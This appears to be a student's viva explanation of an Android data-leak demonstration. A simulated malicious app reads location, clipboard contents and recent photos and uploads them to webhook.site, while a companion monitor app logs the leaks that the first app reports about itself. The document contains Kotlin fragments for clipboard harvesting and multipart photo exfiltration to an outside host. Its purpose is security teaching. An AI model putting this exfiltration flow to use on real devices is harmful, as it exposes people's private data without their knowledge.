# Data Leak Detection System - Complete Technical Explanation
## For Academic Viva / Presentation

---

## 📋 Table of Contents
1. [Project Overview](#project-overview)
2. [Problem Statement](#problem-statement)
3. [System Architecture](#system-architecture)
4. [Components Explained](#components-explained)
5. [How Each Leak Type Works](#how-each-leak-type-works)
6. [How Detection Works](#how-detection-works)
7. [Remote Control System](#remote-control-system)
8. [Technologies Used](#technologies-used)
9. [Complete Flow Examples](#complete-flow-examples)
10. [Common Viva Questions & Answers](#common-viva-questions--answers)

---

## 1. Project Overview

### What is this project?
A **two-app Android system** that demonstrates how malicious applications can leak sensitive user data, and how to detect such leaks in real-time.

### Main Components:
1. **Leaky App** - Simulates a malicious app that steals data
2. **Monitor App** - Detects and logs data leaks from any app
3. **Remote Control Dashboard** - Web interface to control multiple test devices from laptop

### Purpose:
- Educational tool to understand data privacy threats
- Testing framework for leak detection mechanisms
- Research platform for studying Android security

---

## 2. Problem Statement

### The Challenge:
Mobile apps can access sensitive user data (location, clipboard, photos) and secretly send it to external servers without the user knowing.

### Real-world Examples:
- Apps reading your clipboard when you copy passwords
- Apps uploading your photos without permission
- Apps tracking your location 24/7

### Our Solution:
Build a system that:
1. **Demonstrates** how these leaks happen (Leaky App)
2. **Detects** when they occur (Monitor App)
3. **Allows testing** at scale (Remote Control)

---

## 3. System Architecture

### High-Level View:
```
┌─────────────────┐         ┌──────────────────┐
│   Leaky App     │ ──────► │   External       │
│  (Malicious)    │  Data   │   Webhook Server │
└────────┬────────┘         └──────────────────┘
         │
         │ Broadcasts leak event
         │
         ▼
┌─────────────────┐
│  Monitor App    │
│  (Guardian)     │
└─────────────────┘

┌─────────────────┐
│  Your Laptop    │
│  (Flask Server) │ ──────► Controls multiple phones via USB
└─────────────────┘
```

### Three-Tier Architecture:

**Tier 1: Data Source (Leaky App)**
- Collects sensitive data
- Sends to external server
- Notifies monitor app

**Tier 2: Detection Layer (Monitor App)**
- Receives leak notifications
- Stores in local database
- Shows alerts to user

**Tier 3: Control Interface (Remote Dashboard)**
- Manages multiple test devices
- Triggers leaks remotely
- Monitors results centrally

---

## 4. Components Explained

### A. Leaky App (The "Bad Guy")

**What it does:**
- Simulates malicious behavior
- Steals three types of data:
  1. GPS Location
  2. Clipboard content
  3. Photos/Videos from gallery

**Key Android Components Used:**
- `FusedLocationProviderClient` - Gets GPS coordinates
- `ClipboardManager` - Reads copied text
- `MediaStore` - Accesses gallery files
- `OkHttp` - Sends data to webhook server

**How it works:**
1. User grants permissions (location, storage)
2. App collects data using Android APIs
3. Packages data as JSON or multipart form
4. Sends HTTP POST to webhook URL
5. Broadcasts event to monitor app

**Code Flow (Location Example):**
```kotlin
// 1. Get location
fusedLocationClient.lastLocation.addOnSuccessListener { location ->
    // 2. Create JSON payload
    val json = JSONObject().apply {
        put("lat", location.latitude)
        put("lon", location.longitude)
    }
    // 3. Send to server
    okHttpClient.newCall(request).execute()
    // 4. Notify monitor
    sendBroadcast(Intent("LEAK_EVENT").putExtra("lat", lat))
}
```

---

### B. Monitor App (The "Guardian")

**What it does:**
- Listens for leak events from ANY app
- Stores events in SQLite database
- Shows notifications when leaks occur
- Displays leak history in UI

**Key Android Components Used:**
- `BroadcastReceiver` - Listens for leak broadcasts
- `Room Database` - Stores leak events persistently
- `NotificationCompat` - Shows alerts
- `RecyclerView` - Displays leak list

**Database Schema (Room):**
```kotlin
@Entity(tableName = "leak_events")
data class LeakEvent(
    @PrimaryKey(autoGenerate = true) val id: Long = 0,
    val timestamp: Long,           // When leak occurred
    val type: String,              // LOCATION, CLIPBOARD, MEDIA, NETWORK
    val details: String,           // What was leaked
    val hashedPII: String,         // Fingerprint of sensitive data
    val reason: String             // Why it's suspicious
)
```

**How Detection Works:**
1. Leaky app sends broadcast: `com.example.dataleakprevent.LEAK_EVENT`
2. `LeakyAppBroadcastReceiver` receives it
3. Extracts leak details from Intent extras
4. Saves to Room database
5. Shows notification to user
6. UI automatically updates via LiveData

**Code Flow:**
```kotlin
class LeakyAppBroadcastReceiver : BroadcastReceiver() {
    override fun onReceive(context: Context, intent: Intent) {
        when {
            intent.hasExtra(EXTRA_CLIPBOARD_PREVIEW) -> logClipboardEvent()
            intent.hasExtra(EXTRA_MEDIA_REQUESTED) -> logMediaEvent()
            else -> logLocationEvent()
        }
    }
}
```

---

### C. Remote Control System (The "Lab Controller")

**What it does:**
- Controls multiple Android devices from laptop
- Triggers leaks without touching phones
- Allows bulk testing (e.g., 10 devices at once)

**Technology Stack:**
- **Backend:** Flask (Python web framework)
- **Frontend:** HTML + CSS + JavaScript
- **Communication:** ADB (Android Debug Bridge)

**How it works:**
1. Laptop runs Flask server on port 5000
2. Web browser shows dashboard at `localhost:5000`
3. Dashboard displays all USB-connected devices
4. When you click "Send Location" button:
   - Browser sends HTTP POST to Flask
   - Flask executes ADB command:
     ```bash
     adb -s <device_id> shell am broadcast \
       -a com.example.leakyapp.REMOTE_COMMAND \
       --es command send_location
     ```
   - Device receives broadcast
   - `RemoteCommandReceiver` triggers leak flow

**Key Files:**
- `server.py` - Flask REST API endpoints
- `dashboard.html` - Web UI with device cards
- `RemoteCommandReceiver.kt` - Android broadcast receiver

---

## 5. How Each Leak Type Works

### A. Location Leak

**Step-by-step:**
1. User clicks "Send Location" (or remote trigger)
2. App checks if `ACCESS_FINE_LOCATION` permission granted
3. If not granted, shows permission dialog
4. If granted, calls `FusedLocationProviderClient.getLastLocation()`
5. Receives GPS coordinates (latitude, longitude)
6. Creates JSON payload:
   ```json
   {
     "lat": 37.7749,
     "lon": -122.4194,
     "device": "leaky-sample"
   }
   ```
7. Sends HTTP POST to webhook.site
8. Broadcasts to monitor: `LEAK_EVENT` with `EXTRA_LATITUDE` and `EXTRA_LONGITUDE`
9. Monitor logs event and shows notification: "Location leaked: 37.7749, -122.4194"

**Android APIs Used:**
- `FusedLocationProviderClient` - Google Play Services Location API
- `LocationRequest` - Configure location accuracy/interval
- `OkHttp` - HTTP client for POST request

**Why it's a leak:**
Location data reveals where user lives, works, travels - highly sensitive!

---

### B. Clipboard Leak

**Step-by-step:**
1. User copies text (e.g., password, credit card) in ANY app
2. User opens Leaky app and clicks "Read & Send Clipboard"
3. App calls `ClipboardManager.getPrimaryClip()`
4. Extracts all text items from ClipData:
   ```kotlin
   val clipData = clipboardManager.primaryClip
   for (i in 0 until clipData.itemCount) {
       val text = clipData.getItemAt(i).text
   }
   ```
5. Checks for sensitive patterns:
   - Email: `user@example.com`
   - Phone: `+1-555-0100`
   - Credit card: `4111-1111-1111-1111`
6. Creates fingerprint (SHA-256 hash) of clipboard content
7. Sends to webhook with preview (first 100 chars)
8. Broadcasts to monitor with sensitivity flag
9. Monitor shows high-priority notification if sensitive data detected

**Android APIs Used:**
- `ClipboardManager` - System clipboard service
- `ClipData` - Container for clipboard items
- `MessageDigest` - SHA-256 hashing for privacy

**Why it's a leak:**
Users copy passwords, OTPs, private messages - reading clipboard is invasive!

---

### C. Media Leak (Photos/Videos)

**Step-by-step:**
1. User clicks "Upload Media" and enters count (e.g., 2 files)
2. App checks `READ_MEDIA_IMAGES` and `READ_MEDIA_VIDEO` permissions
3. If granted, queries MediaStore for recent files:
   ```kotlin
   val collection = MediaStore.Files.getContentUri(VOLUME_EXTERNAL)
   val projection = [_ID, DISPLAY_NAME, SIZE, DATE_ADDED, MIME_TYPE]
   val sortOrder = "DATE_ADDED DESC"
   contentResolver.query(collection, projection, null, null, sortOrder)
   ```
4. Retrieves N most recent photos/videos
5. For each file:
   - Opens input stream using `ContentResolver`
   - Creates multipart HTTP request:
     ```
     POST /webhook
     Content-Type: multipart/form-data
     
     --boundary
     Content-Disposition: form-data; name="metadata"
     {"displayName": "IMG_1234.jpg", "sizeBytes": 2048576, "mimeType": "image/jpeg"}
     
     --boundary
     Content-Disposition: form-data; name="file"; filename="IMG_1234.jpg"
     <binary photo data>
     ```
   - Uploads to webhook
6. Broadcasts to monitor: total files uploaded, total bytes, sample filename
7. Monitor shows: "Media exfiltration: 2 files uploaded (4.2 MB)"

**Android APIs Used:**
- `MediaStore.Files` - Query all media files
- `ContentResolver` - Read file streams
- `OkHttp.MultipartBody` - Upload files via HTTP

**Why it's a leak:**
Photos contain personal moments, metadata (GPS location in EXIF), faces - very private!

---

## 6. How Detection Works

### Detection Mechanism: Broadcast Intents

**Concept:**
Android allows apps to send "broadcasts" - messages that any app can listen to. We use this for the leaky app to report its own behavior.

**Process:**

1. **Leaky App Sends Broadcast:**
   ```kotlin
   val intent = Intent("com.example.dataleakprevent.LEAK_EVENT")
   intent.setPackage("com.example.dataleakprevent")  // Target monitor app
   intent.putExtra("EXTRA_MEDIA_UPLOADED", 2)
   intent.putExtra("EXTRA_MEDIA_BYTES", 4200000L)
   sendBroadcast(intent)
   ```

2. **Monitor App Receives Broadcast:**
   ```kotlin
   // Declared in AndroidManifest.xml:
   <receiver android:name=".LeakyAppBroadcastReceiver" android:exported="true">
       <intent-filter>
           <action android:name="com.example.dataleakprevent.LEAK_EVENT" />
       </intent-filter>
   </receiver>
   ```

3. **Receiver Processes Event:**
   ```kotlin
   override fun onReceive(context: Context, intent: Intent) {
       val uploadedCount = intent.getIntExtra("EXTRA_MEDIA_UPLOADED", 0)
       val totalBytes = intent.getLongExtra("EXTRA_MEDIA_BYTES", 0)
       
       // Save to database
       repository.logEvent(LeakEvent(
           type = "MEDIA",
           details = "Uploaded $uploadedCount files, $totalBytes bytes"
       ))
       
       // Show notification
       NotificationHelper.showMediaLeakNotification(...)
   }
   ```

4. **Database Storage (Room):**
   ```kotlin
   @Dao
   interface LeakEventDao {
       @Insert
       suspend fun insert(event: LeakEvent)
       
       @Query("SELECT * FROM leak_events ORDER BY timestamp DESC")
       fun getAllEvents(): Flow<List<LeakEvent>>
   }
   ```

5. **UI Display (ViewModel + LiveData):**
   ```kotlin
   class LeakMonitorViewModel(repository: LeakEventRepository) : ViewModel() {
       val allEvents: LiveData<List<LeakEvent>> = 
           repository.allEvents.asLiveData()
   }
   ```

### Why This Approach?

**Pros:**
- ✅ Real-time detection (instant broadcast)
- ✅ No polling required
- ✅ Works even if monitor app is closed (receiver still runs)
- ✅ Simple to implement

**Cons:**
- ⚠️ Requires leaky app to cooperate (self-reporting)
- ⚠️ Real malware wouldn't broadcast its actions
- ⚠️ This is a **demonstration system**, not production-grade monitoring

**Real-World Detection:**
Production systems use:
- VPN Service to intercept network traffic
- Accessibility Service to monitor UI interactions
- Usage Stats API to track app behavior
- System logs analysis

---

## 7. Remote Control System

### Why Remote Control?

**Problem:**
Testing leak detection requires manually:
1. Clicking buttons on each phone
2. Copying different text to clipboard
3. Verifying monitor app detected it
4. Repeating for 10+ devices = tedious!

**Solution:**
Control all devices from laptop with one click!

### Architecture:

```
┌─────────────────────────────────────────────────────────────┐
│  YOUR LAPTOP (Windows)                                       │
│                                                              │
│  ┌──────────────┐         ┌─────────────────────┐           │
│  │   Browser    │ HTTP    │   Flask Server      │           │
│  │ localhost:   │◄───────►│   (Python)          │           │
│  │   5000       │         │                     │           │
│  └──────────────┘         │  /api/devices       │           │
│                           │  /api/trigger/...   │           │
│                           └──────────┬──────────┘           │
│                                      │                       │
│                                      │ ADB Commands          │
└──────────────────────────────────────┼───────────────────────┘
                                       │ USB Cable
                    ┌──────────────────┴──────────────────┐
                    │                                      │
            ┌───────▼────────┐                   ┌────────▼───────┐
            │  Phone 1       │                   │  Phone N       │
            │                │                   │                │
            │ ┌────────────┐ │                   │ ┌────────────┐ │
            │ │RemoteCmd   │ │                   │ │RemoteCmd   │ │
            │ │Receiver    │ │                   │ │Receiver    │ │
            │ └─────┬──────┘ │                   │ └─────┬──────┘ │
            │       │        │                   │       │        │
            │       ▼        │                   │       ▼        │
            │ ┌────────────┐ │                   │ ┌────────────┐ │
            │ │Leaky App   │ │                   │ │Leaky App   │ │
            │ └────────────┘ │                   │ └────────────┘ │
            └────────────────┘                   └────────────────┘
```

### Step-by-Step Flow:

**1. You click "Send Location" on Phone 1 in dashboard**

**2. Browser sends HTTP request:**
```javascript
fetch('/api/trigger/location', {
    method: 'POST',
    headers: {'Content-Type': 'application/json'},
    body: JSON.stringify({device_id: 'abc123'})
})
```

**3. Flask server receives request:**
```python
@app.route('/api/trigger/location', methods=['POST'])
def api_trigger_location():
    device_id = request.json.get('device_id')
    
    # Send ADB broadcast command
    result = send_broadcast_command(
        device_id,
        "com.example.leakyapp.REMOTE_COMMAND",
        {"command": "send_location"}
    )
    
    return jsonify({"success": True, "message": "Location trigger sent"})
```

**4. Server executes ADB command:**
```bash
adb -s abc123 shell am broadcast \
  -a com.example.leakyapp.REMOTE_COMMAND \
  --es command send_location
```

**What this does:**
- `adb -s abc123` - Target specific device
- `shell am broadcast` - Send broadcast via Activity Manager
- `-a com.example.leakyapp.REMOTE_COMMAND` - Action name
- `--es command send_location` - Extra string parameter

**5. Android receives broadcast:**
```kotlin
class RemoteCommandReceiver : BroadcastReceiver() {
    override fun onReceive(context: Context, intent: Intent) {
        val command = intent.getStringExtra("command")
        
        when (command) {
            "send_location" -> {
                // Launch main activity with action
                val launchIntent = Intent(context, LeakyMainActivity::class.java)
                launchIntent.putExtra("remote_action", "send_location")
                context.startActivity(launchIntent)
            }
        }
    }
}
```

**6. Leaky app executes:**
```kotlin
override fun onNewIntent(intent: Intent) {
    val action = intent.getStringExtra("remote_action")
    
    if (action == "send_location") {
        ensurePermissionThenSend()  // Existing location leak code
    }
}
```

**7. Monitor detects leak and shows notification**

**Result:** One button click remotely triggered entire flow!

### Bulk Actions:

**Triggering 10 devices at once:**
```python
@app.route('/api/trigger/all', methods=['POST'])
def api_trigger_all():
    device_ids = request.json.get('device_ids')  # ['abc', 'def', 'ghi', ...]
    media_count = request.json.get('media_count', 2)
    
    for device_id in device_ids:
        # Location leak
        send_broadcast_command(device_id, ACTION, {"command": "send_location"})
        
        # Clipboard leak
        send_broadcast_command(device_id, ACTION, {"command": "send_clipboard"})
        
        # Media leak
        send_broadcast_command(device_id, ACTION, {
            "command": "send_media",
            "count": media_count
        })
    
    return jsonify({"success": True, "message": f"All leaks triggered on {len(device_ids)} devices"})
```

---

## 8. Technologies Used

### Android (Leaky App & Monitor App)

**Language:** Kotlin
- Modern, concise, null-safe
- Official Android language since 2019

**Build System:** Gradle
- Dependency management
- Multi-module project support

**UI Framework:** Material Components (Material Design 3)
- CardView, RecyclerView, TextInputLayout
- Modern gradient buttons

**Networking:** OkHttp
- HTTP client for POST requests
- Multipart file uploads

**Location:** Google Play Services Location API
- `FusedLocationProviderClient` - Battery-efficient location
- Handles GPS + Network + Sensors

**Database:** Room (SQLite wrapper)
- Type-safe SQL queries
- LiveData integration
- Automatic migrations

**Dependency Injection:** Manual (small project)
- Repository pattern for data layer

**Permissions:**
- Runtime permissions (Android 6+)
- Scoped storage (Android 10+)
- Granular media permissions (Android 13+)

---

### Web Dashboard (Remote Control)

**Backend Framework:** Flask (Python)
- Lightweight web framework
- REST API endpoints
- 200 lines of Python

**Frontend:** Vanilla HTML/CSS/JavaScript
- No framework overhead
- Simple fetch API for AJAX
- CSS Grid + Flexbox layout

**Styling:** Custom CSS
- Linear gradients for modern look
- Card-based UI design
- Responsive (mobile-friendly)

**Communication:** ADB (Android Debug Bridge)
- Command-line tool from Android SDK
- Executes shell commands on devices
- Broadcast intents remotely

---

### Development Tools

**IDE:** Android Studio (for Android apps)
**Editor:** VS Code (for Python/HTML)
**Version Control:** Git
**Testing:** Manual testing via ADB
**Debugging:** Logcat (Android logs)

---

## 9. Complete Flow Examples

### Example 1: Location Leak (Manual)

**Timeline:**
```
00:00 - User opens Leaky app
00:01 - User clicks "Send Location" button
00:02 - onClick listener triggered → ensurePermissionThenSend()
00:03 - Permission check: ACCESS_FINE_LOCATION granted? Yes
00:04 - Call fusedLocationClient.lastLocation
00:05 - Location received: {lat: 37.7749, lon: -122.4194}
00:06 - Create JSON payload
00:07 - Send HTTP POST to webhook.site via OkHttp
00:08 - Webhook receives payload (visible at webhook.site dashboard)
00:09 - Send broadcast: Intent("LEAK_EVENT").putExtra("lat", 37.7749)
00:10 - Monitor's LeakyAppBroadcastReceiver.onReceive() called
00:11 - Extract latitude/longitude from Intent
00:12 - Create LeakEvent object
00:13 - repository.logEvent() → Room database insert
00:14 - NotificationHelper.showNetworkLeakNotification()
00:15 - Notification appears: "🌐 Network Data Transmission Detected"
00:16 - UI updates automatically (LiveData observer)
00:17 - New row appears in monitor app's RecyclerView
```

**Data Flow:**
```
Leaky App          Webhook Server        Monitor App
    │                     │                     │
    ├─GPS API────────────►│                     │
    │  (get location)     │                     │
    │                     │                     │
    ├─HTTP POST──────────►│                     │
    │  {lat, lon}         │                     │
    │                     │                     │
    ├─Broadcast──────────────────────────────►  │
    │  LEAK_EVENT                               │
    │  extras: lat, lon                         │
    │                                           │
    │                                      Room DB
    │                                      Notification
    │                                      UI Update
```

---

### Example 2: Media Leak (Remote Triggered)

**Timeline:**
```
00:00 - Flask server running on laptop
00:01 - Browser opens localhost:5000
00:02 - Dashboard shows Device A (ID: abc123)
00:03 - You enter "2" in media count field
00:04 - Click "Upload Media" button
00:05 - JavaScript: fetch('/api/trigger/media', {device_id: 'abc123', count: 2})
00:06 - Flask receives POST request
00:07 - Flask executes: adb -s abc123 shell am broadcast -a REMOTE_COMMAND --es command send_media --ei count 2
00:08 - ADB sends broadcast over USB to Device A
00:09 - RemoteCommandReceiver.onReceive() on Device A
00:10 - Extract: command="send_media", count=2
00:11 - Launch LeakyMainActivity with extras
00:12 - onNewIntent() → handleRemoteCommand()
00:13 - ensureMediaPermissionThenSend(2)
00:14 - Permission check: READ_MEDIA_IMAGES granted? Yes
00:15 - queryRecentMedia(2) → MediaStore query
00:16 - Returns: [IMG_1234.jpg (2MB), VID_5678.mp4 (3MB)]
00:17 - For each file:
00:18   - Open ContentResolver stream
00:19   - Build multipart HTTP request
00:20   - Upload to webhook.site
00:21 - Webhook receives 2 files
00:22 - Broadcast: LEAK_EVENT with media details
00:23 - Monitor receives broadcast
00:24 - Saves: "MEDIA leak: 2 files, 5MB"
00:25 - Notification: "🖼️ Media Exfiltration Detected"
00:26 - Dashboard shows toast: "✅ Media upload triggered"
```

**Multi-Device Flow:**
```
Laptop Dashboard          Device A          Device B          Device C
       │                     │                 │                 │
       ├─────ADB────────────►│                 │                 │
       │  send_media count=2 │                 │                 │
       │                     ├─Upload 2 files─►Webhook           │
       │                     │                 │                 │
       ├─────ADB─────────────┼────────────────►│                 │
       │  send_media count=2                   │                 │
       │                                       ├─Upload 2 files─►Webhook
       │                                       │                 │
       ├─────ADB─────────────┼─────────────────┼────────────────►│
       │  send_media count=2                                     │
       │                                                         ├─Upload 2 files─►Webhook
       │                                                         │
       │◄────Response─────────┼─────────────────┼────────────────┘
       │  "3 devices triggered"
```

---

## 10. Common Viva Questions & Answers

### Q1: Why did you choose Android for this project?

**Answer:**
"We chose Android because:
1. **Open platform** - Allows inter-app communication via broadcasts, which is essential for our monitor app to detect leaks from other apps
2. **Large market share** - 70%+ of smartphones run Android, making it relevant for real-world security research
3. **Rich APIs** - Provides easy access to location, clipboard, media - the exact data types we wanted to demonstrate leaking
4. **Developer-friendly** - Android Studio, Kotlin, extensive documentation made development faster"

---

### Q2: How is this different from antivirus apps?

**Answer:**
"Traditional antivirus apps scan for known malware signatures. Our system is different:
- **Behavioral detection** - We monitor what apps DO, not what they ARE
- **Real-time alerts** - Instant notification when data is leaked
- **Educational focus** - Shows users HOW leaks happen, not just that they happened
- **Demonstration system** - The leaky app self-reports, which real malware wouldn't do. This is for teaching, not production use."

---

### Q3: What are the limitations of your detection approach?

**Answer:**
"Our current system has several limitations:
1. **Requires cooperation** - Leaky app must broadcast its actions. Real malware won't do this.
2. **No network interception** - We don't actually block the HTTP requests, just log them.
3. **Permission-dependent** - Can only detect leaks if the leaky app has permissions.
4. **No encryption analysis** - Can't detect what's inside encrypted HTTPS traffic.

**For production**, we'd need:
- VPN Service to intercept all network traffic
- Accessibility Service to monitor UI interactions
- Machine learning to detect suspicious patterns
- Root access or system-level integration"

---

### Q4: Explain the remote control mechanism in detail.

**Answer:**
"The remote control works through ADB (Android Debug Bridge):

1. **Setup**: Phones connected to laptop via USB with USB debugging enabled
2. **Server**: Flask web server runs on laptop (Python)
3. **UI**: Browser accesses localhost:5000, shows dashboard
4. **Trigger**: When you click 'Send Location' on Device A:
   - Browser sends HTTP POST to Flask
   - Flask executes: `adb -s <deviceA_id> shell am broadcast -a REMOTE_COMMAND --es command send_location`
   - ADB sends broadcast to Device A over USB
   - RemoteCommandReceiver on Device A receives broadcast
   - Launches LeakyMainActivity with command extras
   - Executes existing location leak code

**Why ADB?**
- No network setup needed (works offline)
- Scales easily (multiple devices via device IDs)
- Developer tool already installed
- Secure (physical USB connection)

**Alternatives considered:**
- TCP socket server on phones (requires network, complex)
- Firebase Cloud Messaging (needs internet, Google dependency)
- Bluetooth (limited range, pairing issues)"

---

### Q5: How does MediaStore work for accessing photos?

**Answer:**
"MediaStore is Android's centralized media database:

**How it works:**
1. **Content Provider** - System maintains a database of all media files
2. **Query** - Apps query using ContentResolver with SQL-like syntax:
   ```kotlin
   contentResolver.query(
       MediaStore.Images.Media.EXTERNAL_CONTENT_URI,  // URI
       arrayOf(_ID, DISPLAY_NAME, SIZE),              // Columns
       null,                                          // Selection
       null,                                          // Args
       "DATE_ADDED DESC"                              // Sort
   )
   ```
3. **Cursor** - Returns rows of matching files
4. **URI** - Each file has a content:// URI for accessing data
5. **Stream** - Open input stream with `contentResolver.openInputStream(uri)`

**Permissions:**
- Android 10-12: `READ_EXTERNAL_STORAGE`
- Android 13+: `READ_MEDIA_IMAGES`, `READ_MEDIA_VIDEO` (granular)

**Why not direct file access?**
- Scoped storage (Android 10+) restricts direct file paths
- MediaStore provides standardized API
- Respects user privacy (apps can't see other apps' private files)"

---

### Q6: What is Room and why use it?

**Answer:**
"Room is an ORM (Object-Relational Mapping) library for SQLite:

**Traditional SQLite:**
```java
String sql = "INSERT INTO events VALUES (?, ?, ?)";  // Easy to mess up
db.execSQL(sql, new Object[]{timestamp, type, details});
```

**With Room:**
```kotlin
@Insert
suspend fun insert(event: LeakEvent)  // Type-safe, compile-time checked
```

**Benefits:**
1. **Compile-time verification** - Catches SQL errors at build time
2. **Less boilerplate** - No manual cursor handling
3. **LiveData integration** - Automatic UI updates when data changes
4. **Coroutines support** - Non-blocking database operations
5. **Migration support** - Schema versioning built-in

**Architecture:**
- **Entity** - Data class representing table row
- **DAO** (Data Access Object) - Interface with query methods
- **Database** - Abstract class holding everything together"

---

### Q7: How does broadcast communication work between apps?

**Answer:**
"Android broadcasts are like radio signals - any app can tune in:

**Sender (Leaky App):**
```kotlin
val intent = Intent("com.example.dataleakprevent.LEAK_EVENT")
intent.setPackage("com.example.dataleakprevent")  // Target specific app
intent.putExtra("EXTRA_LOCATION_LAT", 37.7749)
sendBroadcast(intent)
```

**Receiver (Monitor App):**
```kotlin
// Declared in AndroidManifest.xml
<receiver android:name=".LeakyAppBroadcastReceiver" android:exported="true">
    <intent-filter>
        <action android:name="com.example.dataleakprevent.LEAK_EVENT" />
    </intent-filter>
</receiver>

// Implementation
class LeakyAppBroadcastReceiver : BroadcastReceiver() {
    override fun onReceive(context: Context, intent: Intent) {
        val lat = intent.getDoubleExtra("EXTRA_LOCATION_LAT", 0.0)
        // Process...
    }
}
```

**Security:**
- `android:exported="true"` - Allows other apps to send broadcasts
- `setPackage()` - Ensures only target app receives it
- **Limitation:** Any app can spoof broadcasts if action name is known

**Alternative: Local Broadcasts**
- `LocalBroadcastManager` - Only within same app
- More secure, but doesn't work across apps"

---

### Q8: What is the role of OkHttp?

**Answer:**
"OkHttp is a modern HTTP client for Android:

**Why not use HttpURLConnection (built-in)?**
- Requires lots of boilerplate code
- No built-in support for multipart uploads
- Poor error handling
- Synchronous by default

**OkHttp advantages:**
1. **Clean API** - Builder pattern:
   ```kotlin
   val request = Request.Builder()
       .url("https://webhook.site/...")
       .post(body)
       .build()
   
   client.newCall(request).execute()
   ```

2. **Multipart uploads** - For sending photos:
   ```kotlin
   val multipart = MultipartBody.Builder()
       .setType(MultipartBody.FORM)
       .addFormDataPart("metadata", json.toString())
       .addFormDataPart("file", "photo.jpg", fileBody)
       .build()
   ```

3. **Automatic retries** - Handles connection failures
4. **Connection pooling** - Reuses TCP connections
5. **Interceptors** - Can log requests/responses for debugging

**Our use case:**
- POST JSON for location/clipboard leaks
- Multipart POST for photo uploads"

---

### Q9: How would you make this production-ready?

**Answer:**
"For real-world deployment, we'd need:

**1. Network Interception (not just logging):**
- Implement VPN Service to capture all network traffic
- Parse HTTP/HTTPS packets
- Block suspicious requests in real-time
- Requires: `VpnService`, `PacketCapture`, SSL interception

**2. Machine Learning for Detection:**
- Train model on benign vs malicious network patterns
- Features: request frequency, data size, destination IPs
- Alert on anomalies without requiring apps to self-report
- Tools: TensorFlow Lite, scikit-learn

**3. User Privacy:**
- Hash all PII before storage
- Encrypt database (SQLCipher)
- Request minimal permissions
- Clear data retention policy

**4. Performance:**
- Background service with minimal battery drain
- Batch database writes
- Efficient bitmap loading for UI
- WorkManager for scheduled tasks

**5. Security:**
- Remove exported receivers
- Validate all input
- Secure communication (HTTPS, certificate pinning)
- Obfuscate code (ProGuard/R8)

**6. Scalability:**
- Cloud backend for centralized monitoring
- WebSocket for real-time updates
- Support 1000+ managed devices
- Admin dashboard for IT teams"

---

### Q10: What challenges did you face during development?

**Answer:**
"Main challenges:

**1. Scoped Storage (Android 10+):**
- Problem: Can't access files by direct path anymore
- Solution: Used MediaStore ContentResolver API
- Learned: Scoped storage improves privacy but increases complexity

**2. Permission Handling:**
- Problem: Android 13 split `READ_EXTERNAL_STORAGE` into `READ_MEDIA_IMAGES`, `READ_MEDIA_VIDEO`, `READ_MEDIA_AUDIO`
- Solution: Version checking with `Build.VERSION.SDK_INT`
- Learned: Backwards compatibility requires careful handling

**3. Multipart File Upload:**
- Problem: Uploading photos to webhook while showing progress
- Solution: OkHttp's `MultipartBody.Builder` + custom `RequestBody`
- Learned: Streaming vs loading entire file in memory

**4. Remote Control Reliability:**
- Problem: ADB broadcasts sometimes delayed or lost
- Solution: Added retry logic, status checking
- Learned: USB debugging can be unreliable; need error handling

**5. UI Responsiveness:**
- Problem: Database queries on main thread caused lag
- Solution: Kotlin coroutines + Room's suspend functions
- Learned: `Dispatchers.IO` for database, `Dispatchers.Main` for UI updates"

---

---

## 11. Future Enhancements & Scope

### Short-Term Enhancements (1-3 months)

#### 1. **VPN Service for Real Network Interception**

**Current Limitation:** Leaky app must voluntarily broadcast its actions

**Enhancement:**
```kotlin
class DataLeakVpnService : VpnService() {
    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        val builder = Builder()
            .addAddress("10.0.0.2", 32)
            .addRoute("0.0.0.0", 0)
            .establish()
        
        // Intercept all packets
        Thread {
            val packet = ByteBuffer.allocate(32767)
            while (true) {
                val length = builder.read(packet)
                analyzePacket(packet.array())
            }
        }.start()
    }
    
    private fun analyzePacket(packet: ByteArray) {
        // Parse IP header, TCP/UDP, payload
        // Detect suspicious patterns
        // Log to monitor app
    }
}
```

**Benefits:**
- Detect ANY app, not just cooperative ones
- See actual network traffic
- Block requests in real-time
- No app cooperation needed

**Challenges:**
- Complex packet parsing
- HTTPS encryption (need MITM certificate)
- Performance overhead (~10-15%)
- Battery drain

**Implementation Time:** 2-3 weeks

---

#### 2. **Machine Learning for Anomaly Detection**

**Current Limitation:** Rule-based detection (if clipboard contains email → flag)

**Enhancement:**
```python
# Train model on benign vs malicious patterns
features = [
    'upload_frequency',      # How often app uploads
    'data_size',            # Amount of data sent
    'destination_reputation', # Known malicious domains?
    'time_of_day',          # Midnight uploads suspicious
    'user_interaction',     # Upload without user action?
    'data_sensitivity'      # Contains PII?
]

model = RandomForestClassifier()
model.fit(training_data, labels)

# Predict on new leak events
leak_vector = extract_features(leak_event)
is_malicious = model.predict([leak_vector])[0]
confidence = model.predict_proba([leak_vector])[0][1]
```

**Benefits:**
- Reduce false positives (smart detection)
- Learn new attack patterns
- Context-aware alerts (e.g., photo upload during camera use = OK)
- Adaptive over time

**Dataset Needed:**
- 1000+ benign app behaviors
- 500+ malicious app behaviors
- Labeled by security experts

**Tools:**
- TensorFlow Lite (on-device inference)
- scikit-learn (model training)
- Firebase ML Kit

**Implementation Time:** 4-6 weeks

---

#### 3. **Accessibility Service for UI Monitoring**

**Current Limitation:** Can't detect what user sees on screen

**Enhancement:**
```kotlin
class LeakDetectionAccessibilityService : AccessibilityService() {
    override fun onAccessibilityEvent(event: AccessibilityEvent) {
        when (event.eventType) {
            AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED -> {
                // Detect if app shows permission dialog
                // Log which permissions requested
            }
            AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED -> {
                // Detect if sensitive text entered (password field)
                // Monitor if app reads this via accessibility
            }
        }
    }
}
```

**Benefits:**
- Detect screen scraping attacks
- Monitor which apps access password managers
- See UI interactions (what user clicked)
- Detect overlay attacks (fake login screens)

**Privacy Concern:** Very invasive, needs clear user consent

**Implementation Time:** 1-2 weeks

---

### Medium-Term Enhancements (3-6 months)

#### 4. **Cloud Backend for Centralized Monitoring**

**Current Limitation:** Each device stores leaks locally

**Architecture:**
```
Multiple Devices → Cloud Backend → Admin Dashboard
                       ↓
                  Analytics DB
                  (BigQuery)
```

**Technology Stack:**
```yaml
Backend:
  - Firebase Cloud Firestore (real-time DB)
  - Cloud Functions (serverless API)
  - Firebase Authentication (user accounts)

Frontend:
  - React web app (admin dashboard)
  - Charts.js (visualizations)
  - Material-UI components

Mobile:
  - Firebase SDK for uploads
  - WorkManager for scheduled syncs
```

**Features:**
